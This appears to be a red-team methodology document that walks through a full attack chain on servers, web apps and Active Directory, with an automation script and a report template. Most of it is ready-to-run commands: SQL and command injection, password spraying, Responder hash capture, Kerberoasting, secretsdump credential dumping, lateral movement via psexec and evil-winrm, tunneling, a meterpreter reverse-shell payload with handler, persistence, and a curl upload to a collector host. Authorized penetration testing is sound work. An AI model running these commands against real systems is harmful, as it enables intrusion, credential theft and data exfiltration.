# Advanced Server / Website Attack Methodology (`Attack_02`)

> **Authorization required — advanced red-team scope only.** Use only in an
> isolated authorized lab or engagement with explicit rules of engagement,
> defined targets, a tester-owned C2/pivot infrastructure, and a cleanup plan.
> Never run against third-party systems. Never perform destructive actions,
> data destruction, or deployment of persistence outside the agreed lab scope.

## Objective

Chain findings from reconnaissance and `Attack_01` into a multi-stage
adversary simulation that validates deeper impact: evasion and traffic shaping,
advanced exploitation, credential access, Active Directory enumeration,
lateral movement, privilege escalation, C2/persistence simulation, and a
complete ATT&CK-mapped report.

## Preconditions

- Authorization, scope, time window, and emergency stop procedure confirmed.
- Recon and Attack_01 outputs (hosts, services, web paths, candidate
  credentials, confirmed footholds).
- Isolated lab network. Any C2 listener, payload host, or exfiltration target
  must be owned by the testing team and specified in scope.
- Tool inventory: `nmap`, `ffuf`, `feroxbuster`, `wafw00f`, `nuclei`,
  `wpscan`, `sqlmap`, `commix`, `dalfox`, `xsstrike`, `hydra`, `medusa`,
  `netexec`, `crackmapexec`, `enum4linux`, `smbclient`, `responder`,
  `bloodhound-python`, `evil-winrm`, `impacket-scripts`, `hashcat`, `john`,
  `chisel`, `socat`, `msfconsole`, `msfvenom`, `sliver-client`.

## Procedure

### Stage 1 — Plan and consolidate

1. Merge recon + Attack_01 evidence into an attack-path map.
2. Select the minimum viable chain to demonstrate impact (for example:
   web credential weakness → authenticated admin → host foothold → local
   privilege escalation).
3. Define stop conditions, per-stage rate limits, and evidence retention.

### Stage 2 — Evasion and traffic shaping

Keep traffic low and shaped; confirm WAF behavior before aggressive testing:

```bash
wafw00f http://TARGET/
nmap -Pn -sV -T2 --scan-delay 1s -p 80,443,8080,8443 TARGET
ffuf -u http://TARGET/FUZZ -w /usr/share/wordlists/dirb/common.txt -rate 10 -p 0.2 -t 4 -timeout 10 -mc 200,204,301,302,307,401,403
```

Use a tester-controlled interception proxy where required (`mitmproxy` /
Burp Suite) and pivot through tunnels when scope crosses network segments:

```bash
chisel client LAB_C2:8080 R:socks
socat TCP-LISTEN:8443,fork TCP:TARGET:443
```

### Stage 3 — Advanced web and server exploitation

Confirm critical/high CVEs with service-specific templates, then validate
manually with bounded tool options:

```bash
nuclei -u http://TARGET/ -tags cve -severity high,critical -rate-limit 25 -timeout 15 -silent
wpscan --url http://TARGET/ --enumerate vp,vt,u --random-user-agent --plugins-detection mixed
sqlmap -u "http://TARGET/item?id=1" --batch --level=5 --risk=2 --technique=BEUST --threads=2 --timeout 15 --retries 1 --output-dir /tmp/sqlmap-deep
commix --url="http://TARGET/ping?ip=127.0.0.1" --batch --level=3 --risk=2 --timeout=15
dalfox pipe --no-spinner --silence < urls.txt
xsstrike -u "http://TARGET/search?q=test" --crawl
```

Check for chained weaknesses: LFI/RFI, file upload bypass, insecure
deserialization, SSRF, broken access control, and exposed admin panels.

### Stage 4 — Credential access

Bounded password spraying and offline cracking only. Prefer small, targeted
lists over large brute force:

```bash
# SMB / WinRM / LDAP spraying
netexec smb TARGET -u users.txt -p passwords.txt --continue-on-success
netexec winrm TARGET -u users.txt -p passwords.txt --continue-on-success
netexec ldap TARGET -u users.txt -p passwords.txt --continue-on-success

# Protocol-specific bounded brute force
hydra -L users.txt -P passwords.txt -t 4 -f ssh://TARGET
medusa -h TARGET -U users.txt -P passwords.txt -M smbnt -t 4 -f

# Isolated lab only: capture challenge/response hashes
responder -I eth0 -wrv

# Offline cracking
hashcat -m 5600 captured-hashes.txt /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt
john --wordlist=/usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt --format=NetNTLMv2 captured-hashes.txt
```

Kerberos and Windows credential extraction with Impacket (in-scope accounts
only):

```bash
impacket-GetNPUsers DOMAIN/ -dc-ip DC_IP -usersfile users.txt -format hashcat -outputfile asrep-hashes.txt
impacket-GetUserSPNs DOMAIN/USER:PASS -dc-ip DC_IP -request -outputfile kerberoast-hashes.txt
impacket-secretsdump DOMAIN/USER:PASS@TARGET
```

### Stage 5 — Active Directory enumeration

```bash
bloodhound-python -d DOMAIN -u USER -p PASS -ns DC_IP -c All --zip
enum4linux -a TARGET
netexec ldap DC_IP -u USER -p PASS --groups --users
impacket-ldapsearch -h
```

Review BloodHound output for shortest paths to Domain Admin and high-value
targets within scope.

### Stage 6 — Lateral movement

Move only to in-scope systems and capture proof of access:

```bash
evil-winrm -i TARGET -u USER -p PASS
impacket-wmiexec DOMAIN/USER:PASS@TARGET "hostname && whoami"
impacket-psexec DOMAIN/USER:PASS@TARGET
impacket-smbexec DOMAIN/USER:PASS@TARGET
smbclient //TARGET/SHARE -U USER%PASS
ssh USER@TARGET
```

Pivot/tunnel with `chisel` or `socat` as authorized.

### Stage 7 — Privilege escalation

**Linux** — enumerate and validate the easiest path:

```bash
id
uname -a
sudo -l
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab
searchsploit "linux kernel $(uname -r)"
```

**Windows** — enumerate as the foothold user via `evil-winrm` or a session;
run PEAS/PowerUp only from trusted tester-hosted locations:

```powershell
whoami /all
systeminfo
Get-LocalGroupMember -Group Administrators
```

Validate privilege escalation with the least destructive exploit path and
document the before/after identity.

### Stage 8 — C2 and persistence simulation

Use only tester-owned infrastructure and lab-approved mechanisms:

```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=LAB_IP LPORT=LAB_PORT -f elf -o /tmp/lab-payload.elf
msfconsole -q -x "use exploit/multi/handler; set PAYLOAD linux/x64/meterpreter/reverse_tcp; set LHOST LAB_IP; set LPORT LAB_PORT; run"
sliver-client
```

Simulate one persistence mechanism per platform (cron/systemd user unit on
Linux; Run key/Scheduled Task on Windows) strictly in the lab, record the exact
artifact, and schedule removal during cleanup.

### Stage 9 — Collection and exfiltration simulation

Demonstrate access to a designated harmless proof file only, and transfer it
only to the tester-owned lab collection host:

```bash
cat /tmp/lab-proof.txt
curl -sS -X POST -F "file=@/tmp/lab-proof.txt" http://LAB_COLLECTOR:8000/upload
```

Do not exfiltrate real sensitive data outside the authorized lab.

### Stage 10 — Cleanup and report

1. Kill C2 sessions and listeners; remove payloads, webshells, persistence
   artifacts, and created accounts; restore configurations.
2. Report with timeline, attack path, ATT&CK technique mapping, evidence,
   impact, detection opportunities, and prioritized remediation.
3. Securely destroy captured credentials and hashes.

## Automation helper

`run_attack_02.py` (alongside this document) executes gated advanced steps
in-process through `kali_win_core`. Steps only run when their required flags
and files are supplied. Default available enumeration steps: `tls_scan` (https),
`cve_web_scan`, `smb_enum`, plus optional steps listed below:

```powershell
# Preview steps without running anything
.\.venv\Scripts\python.exe .\_methodologies\Attack_02\run_attack_02.py --target 127.0.0.1 --dry-run

# Safe enumeration baseline (authorized lab only)
.\.venv\Scripts\python.exe .\_methodologies\Attack_02\run_attack_02.py --target 127.0.0.1 --authorized-lab --output .\attack02-report.json

# Deeper web validation with explicit URLs
.\.venv\Scripts\python.exe .\_methodologies\Attack_02\run_attack_02.py --target http://127.0.0.1 --authorized-lab --sqli-url "http://127.0.0.1/item?id=1" --cmd-url "http://127.0.0.1/ping?ip=127.0.0.1"

# Credential spraying with supplied lists (bounded lab accounts)
.\.venv\Scripts\python.exe .\_methodologies\Attack_02\run_attack_02.py --target 127.0.0.1 --authorized-lab --spray-protocol smb --users-file .\users.txt --passwords-file .\passwords.txt
```

Optional steps: `deep_sqli` (`--sqli-url`), `command_injection_deep`
(`--cmd-url`), `password_spray` (`--spray-protocol`, `--users-file`,
`--passwords-file`), `ad_bloodhound` (`--domain`, `--username`, `--password`,
`--dc-ip`), `hash_crack` (`--hash-file`, `--hash-mode`), `msf_module`
(`--msf-module`), `payload_generation` (`--payload`, `--lhost`, `--lport`).

## Reporting template

| Field | Content |
| --- | --- |
| Scope and authorization | Targets, dates, rules of engagement |
| Attack path | Recon → Attack_01 → Attack_02 chain, step by step |
| Findings | Title, severity, CVSS/ATT&CK technique, evidence |
| Impact | Demonstrated access and business effect |
| Detection | Log sources and telemetry that would detect each stage |
| Remediation | Specific fixes, config changes, credential rotation |
| Cleanup | Artifacts removed, accounts disabled, sessions closed |
